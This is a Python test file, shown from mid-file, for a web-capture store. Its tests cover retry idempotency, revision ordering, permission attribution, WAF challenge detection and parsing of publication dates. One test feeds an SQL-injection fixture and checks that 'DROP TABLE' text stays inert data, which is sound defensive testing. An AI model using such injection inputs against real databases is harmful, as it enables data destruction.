    restatement under one long licence appended another permission row that read like a fresh grant."""
    st, s = home
    long_basis = "licence " + ("group compliance approval, " * 20)
    _capture(st, s, PAGE_A, granted_by=ALICE, retention_basis=long_basis, promote_uses=("search",))
    out = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                   granted_by=ALICE, retention_basis=long_basis, promote_uses=("search",))
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 1, f"one grant, one row: {len(perms)} rows for {long_basis[:30]}…"
    assert perms[0].basis == long_basis.strip()[:300]
    assert out.resolved_from_record is False and out.version.version == 2


def test_the_same_clock_with_a_different_delivery_is_still_a_collision(home):
    """Resolution is not forgiveness: a repeat that says something else about the delivery is refused outright.

    Different bytes at the same instant are a different id and take the normal revision rules (the tests above);
    the same id with a different *response* — here a different responded_at — is two claims about one moment, and
    the store has always refused to merge them. Nothing is written either way.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE)
    with pytest.raises(IdempotencyConflict, match="already on the record"):
        _capture(st, s, PAGE_A, granted_by=ALICE, responded=T0 + timedelta(seconds=9))
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1]
    assert len(L.permissions(s, "egx-bulletin-1")) == 1


def test_a_retry_that_declares_a_later_answer_cannot_authorise_replacing_the_head(home):
    """G2-1 (Claude Code review of `d4765ce`): the review's probe, written as the regression it lacked.

    Same state as the test above — B's write dies before its attempt row commits, D lands — and then B comes
    back *declaring a later answer* instead of an earlier one. What the record knows has not changed: it never
    took B, and it holds D. The only thing that changed is a timestamp the caller wrote, and a timestamp the
    delivery declares is the one thing this module says elsewhere it will not believe: ``responded_at`` is not
    in ``attempt_id``, so a re-offer can pick any value it likes. If that value decides whether the document
    moves backwards, then whoever re-offers the old bytes decides it — and the refusal the case above records
    becomes a formality anyone can lift by editing a field.

    So the ordering cannot rest on the declared clock at all. What it can rest on is the predecessor the
    caller names after reading the chain (see the test below), which the record can check against its own
    head. A delivery that names nothing is refused whatever clock it carries, and the clock is not what makes
    it a refusal.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)                       # version 1
    other = _hold_write_lock(s)
    try:
        with pytest.raises(cap.CaptureWriteError, match="nothing from it was committed"):
            _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    finally:
        _release_write_lock(other)
    _capture(st, s, PAGE_A.replace(b"1,234", b"1,270"), at=T0 + timedelta(hours=2),
             revision_reason="the quarter closed", granted_by=BOB, promote_uses=("search",))
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2]

    replay = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), responded=T0 + timedelta(hours=7),
                      revision_reason="the source republished the page", granted_by=BOB,
                      promote_uses=("search",), claim=False)
    assert replay.resolved_from_record is False
    assert replay.version is None, ("a caller-declared `responded_at` moved the document back to superseded text: "
                                    f"the record now holds version {replay.version.version if replay.version else '?'} "
                                    "and the head is B's older page")
    assert replay.order_refused, replay.order_refused
    assert "predecessor" in replay.order_refused, f"the refusal must name the claim a caller can supply: {replay.order_refused}"
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2], "the retry put the document back to older text"
    assert replay.attempt.notes and "predecessor" in replay.attempt.notes, "the refusal is on the record, not only in the return"
    assert (st.home / replay.attempt.raw_relpath).read_bytes() == PAGE_B, "retained for review, not thrown away"
    assert len(_attempts(s)) == 3 and _obs_count(s) == 3


# ------------------------------------------------ the retry the review asked for (gate 2, Claude 9f154c9)
def test_a_retry_of_a_rolled_back_delivery_does_not_restore_older_content_once_a_newer_one_landed(home):
    """B's write died before its attempt row committed, D landed, and B came back — the order is now unprovable.

    Nothing on the record says B was ever taken, so the attempt-row resolution cannot help, and no clock B carries
    can say it is the later delivery: B retried at its own instant names the chain it read, which was v1, and v1
    is not the head. The delivery is retained and reported instead — bytes, observation and attempt row on the
    record, document where the record left it — and the refusal says the version id that would let it register.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)                       # version 1
    other = _hold_write_lock(s)
    try:
        with pytest.raises(cap.CaptureWriteError, match="nothing from it was committed"):
            _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",))
    finally:
        _release_write_lock(other)
    newer = _capture(st, s, PAGE_A.replace(b"1,234", b"1,270"), at=T0 + timedelta(hours=2),
                     revision_reason="the quarter closed", granted_by=BOB, promote_uses=("search",))
    assert newer.version.version == 2
    stale = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=("search",), claim=False)
    assert stale.resolved_from_record is False and stale.version is None
    assert stale.order_refused and "no predecessor" in stale.order_refused, stale.order_refused
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2], "the retry put the document back to older text"
    assert len(L.permissions(s, "egx-bulletin-1")) == 2
    assert stale.attempt.notes and "no predecessor" in stale.attempt.notes, "the refusal is on the record, not only in the return"
    assert (st.home / stale.attempt.raw_relpath).read_bytes() == PAGE_B, "retained for review, not thrown away"
    assert len(_attempts(s)) == 3 and _obs_count(s) == 3


def test_an_ordering_the_caller_can_name_is_the_one_ordering_the_delivery_cannot(home, clock):
    """``expected_predecessor`` is a trusted ordering signal: the caller read the chain and says which head it revised.

    A page cannot say it arrived after another page, and this module will not treat a printed date as one, so a
    revision that names nothing is refused — the delivery's own clock can only make the record stricter, never
    looser. Naming the head registers. Naming a version that is *not* the head is refused too: that is a chain
    the record does not hold, and the caller is asked to read it and re-offer.
    """
    st, s = home
    v1 = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    clock.at(T0 + timedelta(hours=6))
    v2 = _capture(st, s, PAGE_A.replace(b"1,234", b"1,270"), at=T0 + timedelta(hours=2),
                  revision_reason="the quarter closed", granted_by=BOB, promote_uses=("search",))
    assert v2.version.version == 2 and v2.version.recorded_at == T0 + timedelta(hours=6)
    at_hours = dict(revision_reason="the source republished the page", granted_by=BOB, promote_uses=("search",))
    bare = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5), claim=False, **at_hours)
    assert bare.version is None and bare.order_refused and "no predecessor" in bare.order_refused, \
        "a revision that names nothing is refused whatever its clock says"
    assert "answered at" in bare.order_refused, "and the record says which clock it looked at, too"
    wrong = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5, minutes=10), expected_predecessor=v1.version.version_id,
                     **at_hours)
    assert wrong.version is None and wrong.order_refused and "names" in wrong.order_refused
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2]
    right = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5, minutes=20), expected_predecessor=v2.version.version_id,
                     **at_hours)
    assert right.order_refused is None and right.version.version == 3
    assert right.version.original_sha256 == C.content_hash(PAGE_B), "the head is now what B said"
    assert right.version.supersedes == v2.version.version_id


def test_a_delivery_the_record_refused_stays_refused_and_a_claimed_re_offer_recovers_it(home, clock):
    """G2-2's second sentence: a refused delivery used to be un-re-offerable, and the refusal was not reported back.

    The attempt row is the delivery's identity, and the row on the record says no version was made. Re-running
    that same delivery answers with its own refusal rather than writing a second claim about one moment, and it
    answers with ``ORDER_REFUSED`` — the earlier code said ``NOT_REGISTERED``, which reads like a body the
    library would not hold rather than an order this system could not establish.

    Recovery is a different claim, not the same one retried: ``expected_predecessor`` is part of what a delivery
    asserts, so a re-offer that names the head is a delivery the record has not seen, and it registers. The
    refusal row stays on the record either way — an append-only history of the order that could not be
    established is not something the later success should erase.
    """
    st, s = home
    v1 = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    clock.at(T0 + timedelta(hours=6))
    head = _capture(st, s, PAGE_A.replace(b"1,234", b"1,270"), at=T0 + timedelta(hours=2),
                    revision_reason="the quarter closed", granted_by=BOB, promote_uses=("search",))
    refused = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5), granted_by=BOB, promote_uses=("search",),
                       revision_reason="the source republished the page", claim=False)
    assert refused.version is None and refused.order_refused
    again = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5), granted_by=BOB, promote_uses=("search",),
                     revision_reason="the source republished the page", claim=False)
    assert again.resolved_from_record is True and again.version is None
    assert again.order_refused == refused.order_refused, "the refusal on the record is the answer the retry gives"
    assert again.version_evidence == "ORDER_REFUSED", again.version_evidence
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2]
    assert len(_attempts(s)) == 3, "the unclaimed retry added no row"

    recovered = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=5), granted_by=BOB, promote_uses=("search",),
                         revision_reason="the source republished the page",
                         expected_predecessor=head.version.version_id)
    assert recovered.resolved_from_record is False and recovered.version.version == 3
    assert recovered.order_refused is None
    assert recovered.version.supersedes == head.version.version_id
    assert [v.version for v in L.versions(s, "egx-bulletin-1")] == [1, 2, 3]
    assert len(_attempts(s)) == 4, "the refusal row is kept: recovery appends, it does not repair"
    held = [a for a in _attempts(s) if a.order_refused]
    assert [a.attempt_id for a in held] == [refused.attempt.attempt_id], "the refusal is still the record's answer to that delivery"


def test_an_identical_retry_that_lands_at_a_later_instant_is_a_retry_not_a_conflict(home, clock):
    """The write clock is not part of what a delivery claims, so a retry carrying a newer one cannot be a conflict.

    The review's case is a worker that died between the write and the ack and re-ran the same delivery hours
    later: same bytes, same url, same instant on the page, different instant for us. Raising here would leave the
    pipeline retrying something it had already succeeded at, so the recorded row answers — and it keeps the
    instant it was first written at, which is the only write instant this system can vouch for.
    """
    st, s = home
    made = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)
    first_write = made.attempt.persisted_at
    clock.at(T0 + timedelta(days=1))
    retry = _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH, run_id="run-2")
    assert retry.resolved_from_record is True and retry.version_evidence == "ATTEMPT_ROW"
    assert retry.attempt.attempt_id == made.attempt.attempt_id
    assert retry.attempt.persisted_at == first_write, "the retry does not move the instant the evidence landed"
    assert retry.version.version == 1 and retry.version.version_id == made.version.version_id
    assert len(_attempts(s)) == 1 and _obs_count(s) == 1
    assert len(L.versions(s, "egx-bulletin-1")) == 1 and len(L.permissions(s, "egx-bulletin-1")) == 1


def test_a_row_re_offered_with_only_a_later_write_instant_is_the_same_claim(home):
    """``put_clocked`` is the layer under ``_resolved``: only the write instant may differ, anything else is a conflict.

    A completed delivery normally never reaches this, because ``_resolved`` answers from the attempt row before
    any write. The layer is what keeps the store's own idempotency rule from firing for a writer that re-runs
    without that short-circuit — the same extraction over the same page an hour later is the same claim at a
    later instant, and ``Store.put`` would read the newer ``persisted_at`` as a second, different claim about one
    id and raise. The instant kept is the first one, because that is the instant from which the evidence has
    genuinely been on the record, and a view before the retry has to be able to find it.
    """
    st, s = home
    row = FetchAttempt(attempt_id="fa_layer_1", run_id="run-1", source_id="egx", origin=C.Origin.DEMO, url=URL,
                       requested_at=T0, outcome=AttemptOutcome.CONTENT, content_sha="a" * 64, persisted_at=T0)
    assert put_clocked(s, row, id_field="attempt_id").attempt_id == "fa_layer_1"
    later = row.model_copy(update={"persisted_at": T0 + timedelta(days=2)})
    kept = put_clocked(s, later, id_field="attempt_id")
    assert kept.persisted_at == T0, "the retry does not move the instant the evidence landed"
    with pytest.raises(IdempotencyConflict):
        put_clocked(s, row.model_copy(update={"error": "a different claim about the same id"}),
                    id_field="attempt_id")


def test_a_retry_of_a_delayed_delivery_answers_with_the_version_it_made_not_the_one_its_clock_shows(home, clock):
    """Recovering a completed delivery's result from durable evidence: the delivery's own instant finds the wrong row.

    B answered at T+1h and was written at T+6h; the next revision landed after that. Looking the version up by
    ``responded_at`` — which is what this used to do — returns the version the document held when B's answer
    arrived, i.e. the one B superseded. The attempt row names the version B produced, so the retry reports it.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by=ALICE, promote_uses=BOTH)                       # version 1
    clock.at(T0 + timedelta(hours=6))
    made_b = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                      granted_by=BOB, promote_uses=BOTH)
    assert made_b.version.version == 2 and made_b.attempt.version_id == made_b.version.version_id
    assert made_b.version.recorded_at == T0 + timedelta(hours=6), "the library row is written at our instant, B's page says another"
    clock.at(T0 + timedelta(hours=9))
    later = _capture(st, s, PAGE_A.replace(b"1,234", b"1,270"), at=T0 + timedelta(hours=8),
                     revision_reason="the quarter closed", granted_by=BOB, promote_uses=BOTH)
    assert later.version.version == 3
    retry = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                     granted_by=BOB, promote_uses=BOTH)
    assert retry.resolved_from_record is True and retry.version.version == 2, retry.version.version
    assert retry.version.version_id == made_b.version.version_id
    by_clock = [v for v in L.versions(s, "egx-bulletin-1") if v.recorded_at <= made_b.attempt.responded_at]
    assert by_clock[-1].version == 1, ("what the old clock-only lookup answered — the version B replaced, not the "
                                       "one B made")


# --------------------------------------------------------------------- what may never be promoted
def test_a_challenge_page_that_arrives_as_http_200_is_recorded_but_never_becomes_evidence(home):
    st, s = home
    res = _capture(st, s, WAF_200)
    assert res.outcome is AttemptOutcome.CHALLENGE and res.attempt.http_status == 200
    assert res.attempt.challenge_marker == "F5_BIGIP_ASM"
    assert not res.valid_content and res.observation is None and res.version is None
    assert _obs_count(s) == 0 and L.versions(s, "egx-bulletin-1") == []
    assert res.attempt.content_sha and (st.home / res.attempt.raw_relpath).read_bytes() == WAF_200


def test_a_refusal_written_after_the_instant_is_stamped_and_reaches_no_earlier_view(home, clock):
    """The non-promotable branch stamps the same trusted clock, so a late refusal cannot count as earlier evidence."""
    st, s = home
    landed = T0 + timedelta(hours=6)
    clock.at(landed)
    res = _capture(st, s, WAF_200, at=T0)
    assert res.outcome is AttemptOutcome.CHALLENGE
    assert res.attempt.persisted_at == landed and res.attempt.requested_at == T0
    assert res.attempt.usable_at == landed, "the row is placed at the write, not at the clock the delivery declares"
    assert X.persistence(s, T0 + timedelta(hours=1))["bounded"] == 0, "not on the record yet, so not counted either"
    assert X.persistence(s, landed)["bounded"] == 1


@pytest.mark.parametrize("body,status,headers,error,expected", [
    (SHELL, 200, {"content-type": "text/html"}, None, AttemptOutcome.EMPTY_TEMPLATE),
    (PAGE_A, 429, {"content-type": "text/html", "Retry-After": "30"}, None, AttemptOutcome.THROTTLED),
    (b"", 302, {"location": "https://example.invalid/login"}, None, AttemptOutcome.REDIRECT),
    (PAGE_A, 503, {"content-type": "text/html"}, None, AttemptOutcome.HTTP_ERROR),
    (b"", None, {}, "timeout: read timed out after 30s", AttemptOutcome.TIMEOUT),
    (b"", None, {}, "transport_error: TLS handshake was reset by peer", AttemptOutcome.TRANSPORT_ERROR),
    (b"", None, {}, "robots_disallowed: path is excluded by robots.txt", AttemptOutcome.ROBOTS_DISALLOWED),
    (b"", None, {}, "budget_exhausted: per-host interval not elapsed", AttemptOutcome.BUDGET_EXHAUSTED),
], ids=["empty-shell", "throttled", "redirect", "server-error", "timeout", "tls-reset", "robots", "budget"])
def test_failures_and_shells_are_attempts_that_stay_out_of_the_evidence_layers(home, body, status, headers, error, expected):
    st, s = home
    res = _capture(st, s, body, status=status, headers=headers, error=error)
    assert res.outcome is expected and not res.valid_content
    assert res.observation is None and res.version is None and res.attempt.observation_id is None
    assert res.attempt.error == error
    assert len(_attempts(s)) == 1 and _obs_count(s) == 0 and L.versions(s, "egx-bulletin-1") == []


def test_a_json_response_is_retained_and_says_why_it_is_not_a_library_document(home):
    st, s = home
    res = _capture(st, s, JSON_SHELL, url="https://example.invalid/api/listing",
                   headers={"content-type": "application/json"})
    assert res.outcome is AttemptOutcome.CONTENT                       # the bytes really did arrive
    assert res.version is None and res.attempt.content_sha
    assert "not promoted to a library version" in res.attempt.notes
    assert res.attempt.raw_relpath.endswith(".json")
    assert _obs_count(s) == 1                                          # an observation with no document is honest


def test_document_text_is_treated_as_data_a_waf_and_a_sqli_attempt_are_both_just_bytes(home):
    st, s = home
    res = _capture(st, s, INJECTION)
    assert res.outcome is AttemptOutcome.CONTENT
    assert res.attempt.content_sha == hashlib.sha256(INJECTION).hexdigest()
    assert (st.home / res.attempt.raw_relpath).read_bytes() == INJECTION
    assert s.query(FetchAttempt) and _obs_count(s) == 1               # the docs table still answers normally
    assert s.conn.execute("SELECT COUNT(*) AS n FROM docs").fetchone()["n"] > 0
    # the injected text never reached a record field other than the retained payload itself
    assert "DROP TABLE" not in res.attempt.url and res.attempt.doc_key == "egx-bulletin-1"


# --------------------------------------------------------------------- replay, immutability, clock rules
def test_a_replayed_run_reopens_the_same_store_and_changes_nothing(home):
    st, s = home
    _capture(st, s, PAGE_A)
    db_path = s.path
    s.close()
    reopened = Store.open(db_path)
    try:
        first_attempt_id = reopened.query(FetchAttempt)[0].attempt_id
        _capture(st, reopened, PAGE_A)                                # same bytes, same instant: a replay
        assert len(reopened.query(FetchAttempt)) == 1
        assert reopened.query(FetchAttempt)[0].attempt_id == first_attempt_id
        assert len(L.versions(reopened, "egx-bulletin-1")) == 1 and _obs_count(reopened) == 1
    finally:
        reopened.close()


def test_an_attempt_row_cannot_be_edited_in_place(home):
    st, s = home
    res = _capture(st, s, PAGE_A)
    tampered = res.attempt.model_copy(update={"outcome": AttemptOutcome.EMPTY_TEMPLATE})
    with pytest.raises(Exception, match="different content"):
        cap.record_attempt(s, tampered)
    assert s.query(FetchAttempt)[0].outcome is AttemptOutcome.CONTENT  # the row on disk is untouched


def test_naive_datetimes_are_refused_rather_than_silently_assumed(home):
    st, s = home
    with pytest.raises(Exception, match="timezone-aware"):
        cap.capture(s, st, source_id="fixture:egx-beta", url=URL, body=PAGE_A, granted_by="synthetic test harness",
                    requested_at=datetime(2026, 11, 3, 9, 0), run_id="run-1")
    assert _attempts(s) == []


def test_a_fetch_caller_cannot_answer_the_grant_question_by_staying_silent(home):
    """The library's permission row names who allowed the retention, so capture must not name them.

    A default of ``"owner"`` here would put an owner decision into every fetch-derived document and no
    later reader could tell it from the owner's real answer, so the parameter has no default at all and
    the call does not compile until a caller takes responsibility for the bytes.
    """
    st, s = home
    with pytest.raises(TypeError, match="granted_by"):
        cap.capture(s, st, source_id="fixture:egx-beta", url=URL, body=PAGE_A,
                    requested_at=T0, run_id="run-1", doc_key="egx-bulletin-1")
    assert _attempts(s) == []
    assert _obs_count(s) == 0
    assert L.versions(s, "egx-bulletin-1") == []


def test_the_grant_the_caller_named_is_the_grant_the_library_records(home):
    """Requiring the parameter is half the gate; the other half is that its value is not swapped.

    A caller can pass a real name and the module can still file the permission row under something else —
    an early version of this code wrote ``"owner"`` there for every fetch, which is a fabricated owner
    decision no later reader can spot. So the string the caller hands over has to reach the row verbatim.
    """
    st, s = home
    res = _capture(st, s, PAGE_A, granted_by="Fatma, financial-sector analyst, 2026-11-03")
    assert res.version is not None
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 1
    assert perms[0].granted_by == "Fatma, financial-sector analyst, 2026-11-03"
    assert "owner" not in perms[0].granted_by.lower()


# --------------------------------------------------------------------- publication claims
def test_a_source_stated_time_is_kept_as_a_claim_with_its_ambiguity_written_down(home):
    st, s = home
    date_only = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02",
                                             observed_at=T0)
    assert date_only.timezone_basis == "NAIVE_ASSERTED"
    assert date_only.parsed_at == datetime(2026, 11, 2, 23, 59, 59, tzinfo=CAIRO)
    assert "date only" in date_only.ambiguity

    offset = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02T08:30:00+02:00",
                                         observed_at=T0)
    assert offset.timezone_basis == "EXPLICIT_OFFSET" and offset.parsed_at.utcoffset() == timedelta(hours=2)
    assert offset.ambiguity is None

    zulu = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02T06:30:00Z",
                                       observed_at=T0)
    assert zulu.timezone_basis == "EXPLICIT_Z" and zulu.parsed_at.utcoffset() == timedelta(0)

    naive_no_tz = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02 08:30:00",
                                              observed_at=T0, assume_tz=None)
    assert naive_no_tz.timezone_basis == "NAIVE_UNKNOWN" and naive_no_tz.parsed_at is None

    assert len(s.query(PublicationClaim)) == 4
    assert all(c.raw_value for c in s.query(PublicationClaim))         # the printed text is never lost


@pytest.mark.parametrize("raw_value,reason", [
    ("2/11/2026 14:05", "day/month order unclear"),
    ("13/13/2026", "impossible date"),
    ("2026-13-40", "impossible date"),
    ("AMQ 3 Tashreen", None),
    ("", None),
], ids=["ambiguous-order", "impossible-ddmm", "impossible-iso", "non-date-text", "blank"])
def test_an_unusable_stamp_is_recorded_as_unparseable_instead_of_being_guessed(home, raw_value, reason):
    st, s = home
    claim = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value=raw_value, observed_at=T0)
    assert claim.timezone_basis == "UNPARSEABLE" and claim.parsed_at is None
    assert claim.raw_value == raw_value
    if reason:
        assert reason in claim.ambiguity
    else:
        assert claim.ambiguity is None or "unclear" not in claim.ambiguity


def test_a_future_claim_is_flagged_and_still_grants_no_earlier_availability(home):
    st, s = home
    future = T0 + timedelta(days=28)
    claim = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta",
                                         raw_value=future.isoformat(), observed_at=T0)
    assert claim.parsed_at == future and "after we observed it" in claim.ambiguity

    res = _capture(st, s, PAGE_A, published_at=future)
    assert res.version.available_at == res.attempt.responded_at < future
    assert s.get_observation(res.attempt.observation_id).published_at == future


def test_the_same_claim_reattested_at_a_later_time_appends_a_second_row(home):
    st, s = home
    a = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02", observed_at=T0)
    b = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02",
                                    observed_at=T0 + timedelta(hours=3))
    assert a.claim_id != b.claim_id and len(s.query(PublicationClaim)) == 2


def test_challenge_markers_are_matched_on_bytes_and_a_clean_page_is_not_flagged():
    assert cap.find_challenge(WAF_200) == "F5_BIGIP_ASM"
    assert cap.find_challenge(b"<html><body><p>Incapsula incident ID: 12000000180123456789</p></body></html>") == "Imperva_Incapsula"
    assert cap.find_challenge(b"<html><body>Just a moment...</body></html>") == "Cloudflare"
    assert cap.find_challenge(PAGE_A) is None
    assert cap.looks_empty(SHELL) and cap.looks_empty(b"  ") and cap.looks_empty(b"")
    assert not cap.looks_empty(PAGE_A) and not cap.looks_empty(WAF_200)
    assert cap.classify(200, WAF_200, {"content-type": "text/html"})[0] is AttemptOutcome.CHALLENGE
    assert cap.classify(200, SHELL, {"content-type": "text/html"})[0] is AttemptOutcome.EMPTY_TEMPLATE
    assert cap.extension_for({"content-type": "text/html; charset=utf-8"}, "https://x.invalid/a") == ".html"
    assert cap.extension_for({}, "https://x.invalid/reports/filing.pdf") == ".pdf"
    assert cap.extension_for({}, "https://x.invalid/download") == ".bin"
